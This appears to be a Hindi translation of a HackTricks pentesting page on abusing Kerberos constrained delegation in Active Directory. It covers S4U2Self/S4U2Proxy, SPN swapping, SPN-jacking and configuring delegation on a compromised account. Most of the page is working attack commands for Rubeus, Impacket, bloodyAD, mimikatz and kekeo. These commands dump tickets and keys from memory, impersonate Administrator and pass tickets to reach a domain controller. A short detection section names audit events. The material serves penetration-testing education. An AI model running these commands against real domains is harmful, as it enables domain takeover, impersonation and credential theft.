# <span class="translation-source-anchor" id="constrained-delegation"></span>कंस्ट्रेन्ड डेलिगेशन

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>कंस्ट्रेन्ड डेलिगेशन

इसका उपयोग करके डोमेन एडमिन किसी कंप्यूटर को किसी मशीन की किसी भी **सेवा** के विरुद्ध **किसी उपयोगकर्ता या कंप्यूटर का प्रतिरूपण** करने की **अनुमति** दे सकता है।

- **उपयोगकर्ता की ओर से स्वयं सेवा (_S4U2self_):** कोई भी **सेवा खाता जिसके पास SPN हो** आमतौर पर किसी भी मनमाने उपयोगकर्ता की ओर से स्वयं को TGS प्राप्त कर सकता है। यदि खाते के _userAccountControl_ में [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) भी है, तो वह TGS **फ़ॉरवर्डेबल** होता है, जिससे प्रोटोकॉल ट्रांज़िशन **क्लासिक सीमित डेलिगेशन** के लिए सीधे उपयोगी बनता है।
- **प्रॉक्सी के ज़रिए उपयोगकर्ता हेतु सेवा (_S4U2proxy_):** कोई **सेवा खाता** **msDS-AllowedToDelegateTo** में सूचीबद्ध SPN के लिए उपयोगकर्ता की ओर से TGS प्राप्त कर सकता है। S4U2Proxy में इस्तेमाल किया जाने वाला साक्ष्य टिकट, डेलिगेट करने वाली सेवा के लिए **फ़ॉरवर्डेबल** टिकट होना चाहिए: या तो पीड़ित से कैप्चर किया गया वास्तविक क्लाइंट-सेवा टिकट, या **S4U2Self + T2A4D** से बनाया गया टिकट।

**ध्यान दें**: यदि AD में किसी उपयोगकर्ता को ‘_खाता संवेदनशील है और इसका डेलिगेशन नहीं किया जा सकता_’ के रूप में चिह्नित किया गया है, या वह **Protected Users** का सदस्य है, तो आमतौर पर सीमित डेलिगेशन के ज़रिए उसका **प्रतिरूपण नहीं कर पाएँगे**। आधुनिक डोमेन में, डेलिगेशन-सक्षम खातों को लक्ष्य बनाते समय केवल RC4 संबंधी मान्यताओं के बजाय **AES** सामग्री को प्राथमिकता दें।

इसका अर्थ है कि यदि आप **सेवा का हैश हासिल कर लेते हैं** , तो आप **उपयोगकर्ताओं का प्रतिरूपण** कर सकते हैं और उनकी ओर से निर्दिष्ट मशीनों पर किसी भी **सेवा** तक **पहुँच** प्राप्त कर सकते हैं (संभावित **विशेषाधिकार-वृद्धि**)।

इसके अलावा, **आपको केवल उस सेवा तक पहुँच नहीं मिलेगी जिसका उपयोगकर्ता प्रतिरूपण कर सकता है, बल्कि किसी भी सेवा तक पहुँच मिलेगी** , क्योंकि SPN (अनुरोधित सेवा का नाम) जाँचा नहीं जाता (टिकट में यह हिस्सा एन्क्रिप्ट/साइन नहीं किया गया है)। इसलिए, यदि आपके पास **CIFS सेवा** की पहुँच है, तो आप उदाहरण के लिए Rubeus में `/altservice` फ़्लैग का उपयोग करके **HOST सेवा** तक भी पहुँच सकते हैं। SPN की अदला-बदली की इसी कमज़ोरी का दुरुपयोग **Impacket getST -altservice** और अन्य टूल भी करते हैं।

इसके अलावा, **DC पर LDAP सेवा की पहुँच** ही **DCSync** का दुरुपयोग करने के लिए आवश्यक है।

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**ऑपरेटर के लिए नोट:** **gMSA/sMSA** की समीक्षा के लिए केवल **ADUC** या BloodHound के स्क्रीनशॉट पर भरोसा न करें। इन खातों में अक्सर सामान्य Delegation टैब दिखाई नहीं देता, इसलिए सीधे **`userAccountControl`** और **`msDS-AllowedToDelegateTo`** एट्रिब्यूट की गणना करें।

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>प्रोटोकॉल-ट्रांज़िशन बनाम केवल-Kerberos सीमित डेलिगेशन

यदि हैक किए गए खाते में **T2A4D** है, तो आमतौर पर केवल सेवा कुंजी/TGT से पूरी **`S4U2Self -> S4U2Proxy`** श्रृंखला पूरी कर सकते हैं।<sup>[[2]](#references)</sup>

यदि उसमें केवल **`msDS-AllowedToDelegateTo`** है (क्लासिक **"केवल Kerberos का उपयोग करें"** मोड), तो भी डेलिगेशन का दुरुपयोग संभव है, लेकिन S4U2Proxy के लिए साक्ष्य टिकट, डेलिगेट करने वाली सेवा हेतु **फ़ॉरवर्डेबल उपयोगकर्ता-से-सेवा टिकट** होना चाहिए। एक तरीका है पीड़ित का TGS **LSASS/ccache** से कैप्चर करना और उसे दूसरे चरण में देना (Rubeus में `/tgs:`)। **नॉन-फ़ॉरवर्डेबल** S4U2Self टिकट क्लासिक सीमित डेलिगेशन के लिए **पर्याप्त** नहीं है; यदि आपके पास यही एकमात्र साक्ष्य टिकट है, तो इसके बजाय [संसाधन-आधारित सीमित डेलिगेशन](resource-based-constrained-delegation.md) देखें।<sup>[[2]](#references)</sup>

एक अन्य सशर्त रास्ता है, पहले डेलिगेट करने वाली सेवा तक [RBCD](resource-based-constrained-delegation.md) हॉप लेना: यदि इससे इच्छित उपयोगकर्ता और सेवा के लिए **फ़ॉरवर्डेबल** टिकट मिलता है, तो उस टिकट को बाद के केवल-Kerberos S4U2Proxy हॉप के साक्ष्य के रूप में जाँचा जा सकता है। पहले टिकट के फ़्लैग, डेलिगेट करने वाली सेवा के SPN, उसकी लक्ष्य-अनुमति सूची और उपयोगकर्ता पर लागू डेलिगेशन प्रतिबंधों की पुष्टि करें; केवल RBCD एट्रिब्यूट का नियंत्रण दूसरे हॉप को प्रमाणित नहीं करता।

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>क्रॉस-डोमेन सीमित डेलिगेशन संबंधी टिप्पणियाँ (2025+)

**Windows Server 2012/2012 R2** से KDC, S4U2Proxy एक्सटेंशन के ज़रिए **डोमेन/फ़ॉरेस्ट के बीच सीमित प्रतिनिधिमंडल** का समर्थन करता है। आधुनिक बिल्ड (Windows Server 2016–2025) में यह व्यवहार बना रहता है और प्रोटोकॉल ट्रांज़िशन का संकेत देने के लिए दो PAC SID जोड़े गए हैं:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) तब, जब उपयोगकर्ता ने सामान्य तरीके से प्रमाणीकरण किया हो।
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) तब, जब किसी सेवा ने प्रोटोकॉल ट्रांज़िशन के ज़रिए पहचान का दावा किया हो।

जब डोमेन के बीच प्रोटोकॉल ट्रांज़िशन का उपयोग किया जाता है, तो PAC में `SERVICE_ASSERTED_IDENTITY` होने की अपेक्षा करें; यह पुष्टि करता है कि S4U2Proxy चरण सफल रहा।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket / Linux टूलिंग (altservice और पूरा S4U)

Impacket के हालिया संस्करण (0.11.x+) Rubeus की तरह ही S4U चेन और SPN स्वैपिंग की सुविधा देते हैं:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

अगर आप पहले उपयोगकर्ता ST बनाना पसंद करते हैं (उदाहरण के लिए, केवल ऑफ़लाइन हैश उपलब्ध हो), तो S4U2Proxy के लिए **ticketer.py** को **getST.py** के साथ इस्तेमाल करें। `tgssub.py` भी तब उपयोगी है, जब आपके पास पहले से काम करने वाला ccache हो और उसी होस्ट के लिए सिर्फ़ सेवा क्लास बदलनी हो। मौजूदा समस्याओं (जब बनाया गया ST, SPN कुंजी से मेल न खाए तो KRB_AP_ERR_MODIFIED) के लिए खुला Impacket इश्यू #1713 देखें।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: सीमित-प्रतिनिधिमंडल के लक्ष्य को रीडायरेक्ट करना

क्लासिक सीमित प्रतिनिधिमंडल, `msDS-AllowedToDelegateTo` में एक **SPN स्ट्रिंग** को अधिकृत करता है, किसी अपरिवर्तनीय लक्ष्य SID को नहीं। S4U2Proxy के दौरान, KDC उस खाते का पता लगाता है जिसके पास वर्तमान में वह SPN है और उस खाते की दीर्घकालिक कुंजी से सेवा टिकट एन्क्रिप्ट करता है। इसलिए, प्रतिनिधिमंडल करने वाले खाते पर नियंत्रण और किसी अन्य सेवा/कंप्यूटर खाते पर `WriteSPN` के साथ, `SeEnableDelegationPrivilege` के बिना भी प्रतिनिधिमंडल की अपरिवर्तित सीमा को रीडायरेक्ट किया जा सकता है।<sup>[[5]](#references)[[6]](#references)</sup>

इसके दो प्रकार हैं:<sup>[[5]](#references)</sup>

- **घोस्ट SPN-jacking:** अनुमत SPN अनाथ हो जाता है, क्योंकि उसका पुराना स्वामी हटा दिया गया, उसका नाम बदल दिया गया या उससे SPN हटा दिया गया। इसे सीधे वांछित लक्ष्य खाते में जोड़ें।
- **लाइव SPN-jacking:** SPN अब भी स्रोत खाते का है। डुप्लिकेट-SPN सत्यापन आम तौर पर गंतव्य पर लिखने से रोकता है, इसलिए दोनों ऑब्जेक्ट पर `WriteSPN` चाहिए: इसे स्रोत से हटाएँ, लक्ष्य में जोड़ें, टिकट प्राप्त करें और मूल पंजीकरण बहाल करें।

निम्नलिखित संक्षिप्त Linux प्रक्रिया एक अनुमत SPN को स्थानांतरित करती है, समझौता किए गए प्रतिनिधिमंडल प्रिंसिपल के रूप में S4U चलाती है और टिकट के सेवा नाम को नए लक्ष्य पर उपयोगी सेवा के नाम से बदल देती है।<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` दूसरा, अलग प्रिमिटिव है। S4U2Proxy टिकट उस खाते के लिए एन्क्रिप्ट किया गया था जिसके पास अब `$DELEGATED_SPN` है; चूँकि टिकट सेवा नाम (`sname`) एन्क्रिप्ट किए गए टिकट बॉडी के बाहर होता है, टूलिंग किसी अन्य सेवा क्लास/होस्टनाम को प्रतिस्थापित कर सकती है, जिसकी सेवा उसी खाते की कुंजी का उपयोग करती है। SPN-jacking पहले यह बदलता है कि टिकट को **किस खाते की कुंजी** सुरक्षित करती है, जबकि सेवा-क्लास प्रतिस्थापन यह बदलता है कि टिकट **कहाँ प्रस्तुत किया जाता है**।<sup>[[5]](#references)[[6]](#references)</sup>

लाइव जैकिंग में, वैध सेवा को बाधित होने से बचाने के लिए टिकट प्राप्त करते ही LDAP के दोनों बदलाव उलट दें। कंप्यूटर-खाता ऑडिटिंग सक्षम वाले DC पर Security इवेंट **4742** खोजें, जहाँ `servicePrincipalName` को एक कंप्यूटर से हटाकर कुछ ही समय बाद दूसरे कंप्यूटर में जोड़ा गया हो—खासकर तब, जब SPN होस्टनाम गंतव्य के `dNSHostName` से अलग हो। इसे इवेंट **4769** से जोड़कर देखें: S4U2Self क्लाइंट/सेवा के रूप में एक ही खाते को प्रस्तुत करता है, जबकि S4U2Proxy **Transited Services** भरता है।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>नियंत्रित खाते पर प्रतिनिधिमंडल कॉन्फ़िगर करना

इस तरीके के लिए कंप्यूटर या सेवा खाते के प्रतिनिधिमंडल एट्रिब्यूट पर **प्रभावी लेखन पहुँच** (उदाहरण के लिए, `GenericAll`, या `WriteDACL` के बाद ACL में बदलाव) **और** LDAP बदलाव करने वाले खाते के लिए `SeEnableDelegationPrivilege` उपयोगकर्ता अधिकार आवश्यक है। Microsoft को यह विशेषाधिकार तब आवश्यक होता है, जब `msDS-AllowedToDelegateTo` में संशोधन किया जाता है; केवल ऑब्जेक्ट-नियंत्रण अधिकार इसे दरकिनार नहीं कर सकते। प्रोटोकॉल-ट्रांज़िशन डेलिगेशन सेट करने के लिए **bloodyAD** जैसे LDAP क्लाइंट का उपयोग करने से पहले, दोनों पूर्वापेक्षाएँ जाँचें डेलिगेशन।<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

मौजूदा कंप्यूटर खाता एक उम्मीदवार हो सकता है, भले ही `ms-DS-MachineAccountQuota` शून्य हो; यह कोटा डिफ़ॉल्ट रूप से नया कंप्यूटर बनाने के तरीके को सीमित करता है, किसी मौजूदा ऑब्जेक्ट पर अधिकारों को नहीं। कॉन्फ़िगर किए गए डेलिगेशन का उपयोग करने के लिए, आपको डेलिगेट करने वाले खाते की कुंजी या पासवर्ड पर नियंत्रण, एक मान्य सर्विस प्रिंसिपल नेम और ऐसे लक्षित उपयोगकर्ता की भी आवश्यकता होगी जिसके क्रेडेंशियल डेलिगेट किए जा सकते हों। इन शर्तों और डायरेक्टरी तक प्रभावी पहुँच की अलग-अलग जाँच करनी चाहिए।

- चरण 1: **अनुमत सेवा का TGT प्राप्त करें**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> कंप्यूटर पर SYSTEM हुए बिना TGT टिकट या **RC4** या **AES256** प्राप्त करने के **अन्य तरीके भी हैं** , जैसे Printer Bug और unconstrained delegation, NTLM relaying तथा Active Directory Certificate Service का दुरुपयोग
>
> **केवल वह TGT टिकट (या उसका हैश) होने पर, आप पूरे कंप्यूटर से समझौता किए बिना यह हमला कर सकते हैं।**

- चरण 2: **उपयोगकर्ता का प्रतिरूपण करके सेवा के लिए TGS प्राप्त करें**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**ired.team पर अधिक जानकारी।**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) और [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Kerberos Constrained Delegation का अवलोकन (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Impacket के साथ डेलिगेशन का दुरुपयोग (भाग 2): Constrained Delegation (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberos प्रतिबंधित प्रत्यायोजन (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Killed the Domain: आक्रामक Kerberos का अवलोकन (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: WriteSPN के दुरुपयोग का एक सीमांत मामला](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB समुद्री डाकू](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
